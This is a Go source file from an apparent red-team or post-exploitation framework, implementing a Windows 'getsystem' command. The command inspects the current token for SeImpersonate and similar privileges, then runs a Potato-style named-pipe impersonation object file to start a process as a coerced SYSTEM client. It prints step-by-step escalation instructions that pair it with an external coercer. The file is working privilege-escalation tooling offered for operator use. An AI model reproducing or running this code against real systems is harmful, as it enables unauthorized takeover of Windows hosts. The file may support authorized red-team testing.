//go:build !nocap_bof && windows

package command

import (
	"fmt"
	"strings"
	"unsafe"

	"golang.org/x/sys/windows"

	"internal/sync-mesh/pkg/bof"
	"internal/sync-mesh/pkg/bof/potatobof"
)

// getSystemDetect is the read-only probe: it never elevates, it reports what the
// current token can do and which Potato half applies. Everything it prints is
// derived from the live process token (x/sys/windows), not assumed.
func getSystemDetect() (string, error) {
	var sb strings.Builder
	sb.WriteString("getsystem — Windows privilege-escalation probe (read-only)\n\n")

	tok := windows.GetCurrentProcessToken()
	if u, err := tok.GetTokenUser(); err == nil && u != nil && u.User.Sid != nil {
		sb.WriteString("  user SID:  " + u.User.Sid.String() + "\n")
	}
	sb.WriteString("  elevated:  " + yesNo(tok.IsElevated()) + "\n")

	// The privileges that decide which machinery is usable. SeImpersonate is the
	// one the in-tree impersonation half needs; the rest are context for the
	// operator (what a service account would let them do).
	type privRow struct{ name, why string }
	rows := []privRow{
		{"SeImpersonatePrivilege", "REQUIRED by the in-tree half (CreateProcessWithTokenW)"},
		{"SeAssignPrimaryTokenPrivilege", "alternative to SeImpersonate for CreateProcessAsUser"},
		{"SeDebugPrivilege", "would allow direct token theft from privileged processes (not this BOF)"},
		{"SeTcbPrivilege", "act as part of the OS"},
		{"SeBackupPrivilege", "read SAM/registry/ntds bypassing ACLs"},
		{"SeRestorePrivilege", "write any file bypassing ACLs"},
	}
	sb.WriteString("\n  token privileges:\n")
	for _, r := range rows {
		present, enabled, err := tokenPrivilege(tok, r.name)
		switch {
		case err != nil:
			sb.WriteString(fmt.Sprintf("    %-32s ?  (%v)\n", r.name, err))
		case !present:
			sb.WriteString(fmt.Sprintf("    %-32s -  not held\n", r.name))
		default:
			state := "held (disabled)"
			if enabled {
				state = "ENABLED"
			}
			sb.WriteString(fmt.Sprintf("    %-32s +  %s — %s\n", r.name, state, r.why))
		}
	}

	imp, impEnabled, _ := tokenPrivilege(tok, "SeImpersonatePrivilege")
	sb.WriteString("\n  methods:\n")
	if imp {
		hint := "SeImpersonatePrivilege is held but DISABLED — enable it first"
		if impEnabled {
			hint = "SeImpersonatePrivilege is ENABLED — `getsystem run ...` can start a process as the impersonated client"
		}
		sb.WriteString("    impersonate  IN-TREE  — " + hint + "\n")
	} else {
		sb.WriteString("    impersonate  IN-TREE  — needs SeImpersonatePrivilege (not held here); typical of service " +
			"accounts (IIS/MSSQL app pool, scheduled tasks, …)\n")
	}
	sb.WriteString("    spooler      EXTERNAL — PrintSpoofer-style: coercer fires RpcRemoteFindFirstPrinterChangeNotificationEx at \\\\localhost; NOT built in\n")
	sb.WriteString("    godpotato    EXTERNAL — DCOM/RPC coercion; NOT built in\n")
	sb.WriteString("    sweetpotato  EXTERNAL — multi-primitive coercion; NOT built in\n")

	sb.WriteString("\n  how to escalate with this build:\n")
	sb.WriteString("    1) getsystem selftest          # prove the impersonation half on THIS host (no exploit)\n")
	sb.WriteString("    2) getsystem run --pipe rd_evil --cmd 'cmd /c whoami' --timeout 60\n")
	sb.WriteString("    3) concurrently fire your coercion so a SYSTEM service connects to \\\\.\\pipe\\rd_evil\n")
	sb.WriteString("       (the coercion is NOT in this BOF — see `armory list` for reference objects)\n")
	return sb.String(), nil
}

func getSystemSelfTest() (string, error) {
	obj, err := potatobof.Object("windows", "x64")
	if err != nil {
		return "", err
	}
	// A concrete command exercises CreateProcessWithTokenW too, not just the
	// token duplication; if SeImpersonate is absent the BOF says so explicitly.
	args := potatobof.Args(potatobof.ModeSelfTest, "", "cmd.exe /c whoami /user", 0)
	res := bof.RunNamed("getsystem selftest", obj, "go", args)
	if res.Err != nil {
		return "", fmt.Errorf("getsystem selftest failed to run: %w", res.Err)
	}
	out := res.Output
	if out == "" {
		out = "[BOF ran but produced no output]"
	}
	return out + "\n[i] selftest proves the impersonation primitive only — the client is this same user, " +
		"so nothing escalates. A real run needs an external coercer to connect a SYSTEM client.", nil
}

func platformGetSystemRun(o getSystemOptions) (string, error) {
	switch o.Method {
	case "", "impersonate", "pipe", "auto":
		// The only in-tree method.
	default:
		return "", fmt.Errorf("method %q is not built in-tree; this rascal ships only the named-pipe "+
			"impersonation half (`--method impersonate`). Coercion methods (spooler/godpotato/sweetpotato/"+
			"printspoofer) are operator-supplied — see the armory reference catalog\n%s", o.Method, getSystemUsage)
	}
	obj, err := potatobof.Object("windows", "x64")
	if err != nil {
		return "", err
	}
	args := potatobof.Args(potatobof.ModeImpersonate, o.Pipe, o.Cmd, o.Timeout)
	res := bof.RunNamed("getsystem impersonate "+o.Pipe, obj, "go", args)
	if res.Err != nil {
		return "", fmt.Errorf("getsystem impersonate failed: %w", res.Err)
	}
	out := res.Output
	if out == "" {
		out = "[BOF ran but produced no output]"
	}
	out += "\n[i] this BOF owns \\\\.\\pipe\\" + strings.TrimPrefix(o.Pipe, `\\.\pipe\`) +
		" and does NOT coerce; if no client connected, fire your coercion concurrently."
	return out, nil
}

// tokenPrivilege reports whether the token holds `name` and, if so, whether it is
// currently enabled. It resolves the name to a LUID once and scans the token's
// privilege list — no assumption that a privilege is present because the account
// "usually" has it.
func tokenPrivilege(tok windows.Token, name string) (present, enabled bool, err error) {
	n, err := windows.UTF16PtrFromString(name)
	if err != nil {
		return false, false, err
	}
	var luid windows.LUID
	if err := windows.LookupPrivilegeValue(nil, n, &luid); err != nil {
		return false, false, err
	}
	privs, err := tokenPrivileges(tok)
	if err != nil {
		return false, false, err
	}
	for _, p := range privs {
		if p.Luid == luid {
			return true, p.Attributes&windows.SE_PRIVILEGE_ENABLED != 0, nil
		}
	}
	return false, false, nil
}

func tokenPrivileges(tok windows.Token) ([]windows.LUIDAndAttributes, error) {
	var n uint32
	err := windows.GetTokenInformation(tok, windows.TokenPrivileges, nil, 0, &n)
	if err != nil && err != windows.ERROR_INSUFFICIENT_BUFFER {
		return nil, err
	}
	if n == 0 {
		return nil, nil
	}
	buf := make([]byte, n)
	if err := windows.GetTokenInformation(tok, windows.TokenPrivileges, &buf[0], n, &n); err != nil {
		return nil, err
	}
	tp := (*windows.Tokenprivileges)(unsafe.Pointer(&buf[0]))
	return tp.AllPrivileges(), nil
}

func yesNo(b bool) string {
	if b {
		return "yes"
	}
	return "no"
}
